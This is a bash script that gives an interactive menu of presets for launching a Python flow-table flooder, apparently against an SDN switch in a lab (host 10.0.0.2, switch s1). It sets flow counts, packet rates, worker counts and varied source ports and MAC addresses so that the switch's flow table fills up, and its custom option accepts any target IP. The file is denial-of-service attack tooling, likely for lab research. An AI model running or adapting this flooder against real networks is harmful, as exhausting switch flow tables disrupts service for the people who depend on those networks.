#!/usr/bin/env bash
# attack_menu.sh - interactive helper to launch flooder/renewer presets.

FLOODER="flow_flooder.py"

echo "Select an attack preset:"
echo " 1) Flood 256 (default) - num=300, rate=400, vary-mac"
echo " 2) Flood heavy - num=500, rate=800, vary-mac"
echo " 3) Flood low rate - num=300, rate=150, vary-mac"
echo " 4) Custom: ask for options"
read -p "Choice [1-4]: " CHOICE

case "$CHOICE" in
  1)
    ARGS="--dst 10.0.0.2 --num 300 --rate 400 --vary sport --vary-mac --workers 6 --until-full --table-max 256 --switch s1 --dport 12345"
    ;;
  2)
    ARGS="--dst 10.0.0.2 --num 500 --rate 800 --vary sport --vary-mac --workers 8 --until-full --table-max 256 --switch s1 --dport 12345"
    ;;
  3)
    ARGS="--dst 10.0.0.2 --num 300 --rate 150 --vary sport --vary-mac --workers 4 --until-full --table-max 256 --switch s1 --dport 12345"
    ;;
  4)
    read -p "Target IP: " DST
    read -p "Num flows: " NUM
    read -p "Rate (pps): " RATE
    read -p "Workers: " WORKERS
    read -p "Table max: " TABLE_MAX
    ARGS="--dst ${DST:-10.0.0.2} --num ${NUM:-300} --rate ${RATE:-400} --vary sport --vary-mac --workers ${WORKERS:-6} --until-full --table-max ${TABLE_MAX:-256} --switch s1 --dport 12345"
    ;;
  *)
    echo "Invalid choice"; exit 1
    ;;
esac

echo "Launching flooder with: $ARGS"
sudo python3 "$FLOODER" $ARGS
